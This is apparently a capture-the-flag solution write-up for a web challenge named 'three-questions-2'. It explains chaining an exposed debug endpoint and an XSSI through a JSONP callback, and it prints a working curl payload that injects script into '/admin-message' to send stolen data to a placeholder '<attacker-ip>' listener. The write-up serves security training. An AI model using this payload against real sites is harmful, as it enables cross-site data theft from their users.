# three-questions-2 Solution

## Automated Testing 
`python3 solution.py <challenge-url>`

## High-level overview

This challenge is solved by chaining 2 vulnerabilities, exposed debug endpoint from the precvious level and an XSSI. Poking around the challenge you will find that, 

1. Visiting `/debug/game-state?user_id=<numeric-user-id>` reveals the index in `characters.js`.
2. The `user_id` cookie is a SHA1 hash of that numeric ID, so you can brute-force the original integer locally before calling the debug endpoint.
3. There is a JSONP endpoint `/characters.js?callback=...`.
4. You can send an XSSI payload through `/admin-message`. If you are curious - `message` is rendered with `|safe` and the CSP is,
```
Content-Security-Policy: default-src 'self';script-src 'self' 'unsafe-inline';connect-src *;img-src * data:;style-src-elem 'self' fonts.googleapis.com fonts.gstatic.com;font-src 'self' fonts.gstatic.com fonts.googleapis.com
```
5. You can exfiltrate `/characters.js` using `<img>` to an attacker listener.

## Steps to steal `/characters.js`

### 1) Start a receiver
If you want to use `solution.py` - you need to deploy `store-js.py` and `pop-recent-file.py` as GCP Cloud functions. And update the referenced in `solution.py`. Alternatively you can use an online request bin service. 

### 2) Send malicious payload to `/admin-message`

Replace `<attacker-ip>` with your listener host and `<challenge-url>` with challenge URL. 

```bash
curl -X POST --data-urlencode 'payload=<script>function leak(d){(new Image()).src="http://<attacker-ip>/?d="+encodeURIComponent(btoa(JSON.stringify(d)))}</script><script src="/characters.js?callback=leak"></script>' http://<challenge-url>/admin-message
```

### 3) Read leaked data from receiver output

`receiver.py` prints decoded JSON when `d` is received.

You should see a payload like:

```json
{"characters":[{"name":"...","show":"..."}, ...]}
```

